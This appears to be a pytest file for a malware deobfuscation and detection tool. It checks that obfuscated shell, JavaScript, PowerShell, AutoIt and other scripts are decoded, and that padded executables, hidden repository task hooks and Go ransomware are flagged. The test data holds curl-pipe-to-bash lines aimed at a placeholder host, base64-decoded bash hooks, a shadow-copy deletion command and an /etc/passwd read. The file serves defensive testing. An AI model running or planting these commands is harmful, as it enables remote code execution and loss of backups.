"""What a pass over real malware and two batteries of current techniques left unread: hidden commands of packages, commands that other
programs print, scripts that read their own file, whole programs as text, padded programs and Go 1.16."""

from __future__ import annotations

import base64
import time
from pathlib import Path

import pytest

import make_samples as ms
from docutracex import devpkg, hidden
from docutracex.codeanalysis import case, garble
from docutracex.golang import binfmt, detect, telltales
from docutracex.resolve import au3_eval, dyn_eval, js_eval, ps_eval, py_eval, sh_eval

H = "https://portal-facturas.example/a.sh"


def _ran(s) -> list[str]:  # noqa: ANN001
    return [x.data if isinstance(x.data, str) else x.data.decode("latin-1") for x in s.stages]


def _xor(text: str, key: bytes = b"Z") -> bytes:
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(text.encode()))


def test_commands_that_another_program_prints() -> None:
    ran = [x.strip() for x in _ran(sh_eval.resolve(ms.sh_printed_xor_sh().decode()))]
    assert [n for n in ("uno", "dos", "tres") if f"curl -fsSL https://portal-facturas.example/{n}.sh | bash" in ran] == ["uno", "dos", "tres"]


@pytest.mark.parametrize(("code", "want"), [
    ("o=a;o+=b;eval $o", "ab"), ("s=abcd;i=2;eval \"${s:i:2}\"", "cd"), ("k=90;s=32;eval \"id $((16#${s:0:2}^k))\"", "id 104"),
    ("x(){ local s=$1 o=; for((i=0;i<4;i+=2));do o+=${s:i:2};done;echo \"$o\"; }\neval \"$(x id-u)\"", "id-u"),
    ("for w in 'a b' $z c; do printf '%s,' \"$w\"; done | sh", "a b,c,"), ("l='x y'\nfor w in $l; do echo $w; done | sh", "x\ny\n"),
    ("if [ 1 = 1 ]; then echo id; fi | bash", "id\n")])
def test_shell_loops_and_texts(code: str, want: str) -> None:
    assert want in _ran(sh_eval.resolve(code))


def test_what_a_program_prints_has_bounds() -> None:
    t0 = time.monotonic()
    sh_eval.resolve("\n".join(f"python3 -c \"print('x'*{n})\" | sh" for n in range(3000)))
    sh_eval.resolve("python3 -c \"import os;os.system('python3 -c 1');print(open('/etc/passwd').read())\" | sh")
    sh_eval.resolve("for x in " + "$a " * 20000 + "; do echo $x; done | sh")
    sh_eval.resolve("for" * 50000 + " done" * 50000)
    assert time.monotonic() - t0 < 60
    assert not any(s.startswith("root:") for s in _ran(sh_eval.resolve("python3 -c \"print(open('/etc/passwd').read())\" | sh")))


def test_javascript_rest_and_buffers() -> None:
    data = ".".join(map(str, _xor("calc('x')")))
    assert _ran(js_eval.resolve(f"const {{k,...r}}={{k:90,p:'{data}'}};const f=({{p}})=>p.split('.').map(Number).map(n=>n^k);eval(String.fromCharCode(...f(r)));")) == ["calc('x')"]
    b = base64.b64encode(_xor("calc('y')")).decode()
    assert _ran(js_eval.resolve(f"eval(Buffer.from('{b}','base64').map(c=>c^90).toString());")) == ["calc('y')"]


def test_ruby_perl_and_php() -> None:
    b = base64.b64encode(_xor("system('id')", b"k9Zq")).decode()
    assert "system('id')" in _ran(dyn_eval.resolve_lang(f"require 'base64'\neval Base64.decode64('{b}').bytes.each_with_index.map{{|b,i| (b ^ 'k9Zq'.bytes[i % 4]).chr}}.join", "Ruby"))
    assert "".join(dyn_eval.resolve_lang("print map{chr(ord($_)^90)}split//,'" + _xor("id").decode("latin-1") + "';", "Perl").printed) == "id"
    assert "".join(dyn_eval.resolve_lang("<?php echo 'i'.'d';", "PHP").printed) == "id"
    assert "".join(py_eval.resolve("import sys\nprint(sys.stdin.read()[::-1], end='')", "", b"di").printed) == "id"


def test_powershell_reads_its_own_file() -> None:
    (code,) = _ran(ps_eval.resolve(ms.ps_reads_itself_ps1().decode()))
    assert "https://portal-facturas.example/etapa.exe" in code
    assert _ran(ps_eval.resolve("$a=@{b=@{c='calc'}};$x=echo $a.b.c;iex $x")) == ["calc"]                 # a member of a member, as an argument
    assert _ran(ps_eval.resolve("$n='calc';iex $n\\x.txt")) == ["calc\\x.txt"]


def test_a_whole_program_as_text_in_autoit() -> None:
    (st,) = au3_eval.resolve(ms.au3_whole_program().decode()).stages
    assert len(st.data) > 700_000 and b"https://portal-facturas.example/etapa" in st.data
    t0 = time.monotonic()
    au3_eval.resolve("Dim $b[900]\nLocal $a='" + "x" * 1000 + "'\nFor $i=1 To 14\n$a &= $a\nNext\nFor $i=0 To 800\n$b[$i]=$a & $i\nNext\n")
    assert time.monotonic() - t0 < 20


def test_a_program_behind_padding() -> None:
    at, pe = hidden.padded_program(ms.padded_program_bin())
    assert at == 9 and pe[:2] == b"MZ"
    assert hidden.padded_program(ms._beside_stage(32)) is None                              # nothing in front
    assert hidden.padded_program(b"xMZ" * 2000) is None and hidden.padded_program(b"\x01" * 9 + pe + bytes(len(pe))) is None      # a part of something bigger
    assert hidden.padded_program(b"MZ") is None and hidden.padded_program(b"12MZ" + b"\xff" * 62) is None


def test_hidden_commands_of_a_repository(tmp_path: Path) -> None:
    import io
    import zipfile
    files = []
    with zipfile.ZipFile(io.BytesIO(ms.repo_hidden_commands_zip())) as z:
        for n in z.namelist():
            p = tmp_path / n.replace("/", "_")
            p.write_bytes(z.read(n))
            files.append((n, p))
    res = devpkg.read(files, "x.zip", b"PK\x03\x04")
    got = {name: data.decode() for name, data, _o in res["carried"]}
    assert set(got) == {"tasks.json.command.sh", "ci.yml.command.sh"} and all(c.startswith("echo ") and c.endswith("| base64 -d | bash") for c in got.values())


def test_go_116_and_what_ransomware_says() -> None:
    data = ms.go_ransomware_116_elf()
    r = detect.identify(data)
    names = case.go_names(data, r)
    assert r["pclntab"]["version_range"] == "1.16-1.17" and "main.main" in {n["name"] for n in names}
    if garble.available():
        texts = [{"text": t["value"], "function": t["function"]} for t in garble.inline(data, binfmt.parse(data), names)]
        assert "vssadmin.exe delete shadows /all /quiet" in {t["text"] for t in texts}
        assert {f["rule"] for f in telltales.read(texts, "x")} == {"go:ransomware"}
    assert telltales.read([{"text": "vssadmin.exe delete shadows /all", "function": "main.x"}], "x") == []


def test_texts_in_the_making_are_not_texts() -> None:
    whole = "abcdefghijklmnopqrstuvwxyz0123456789"
    got = [[1, whole[:n].encode().hex(), 1, 5, 0x10] for n in range(4, 34)] + [[1, b"Login Data".hex(), 1, 6, 0x20]]
    assert garble._growing(got, {1: "main.x"}) == {0x10}
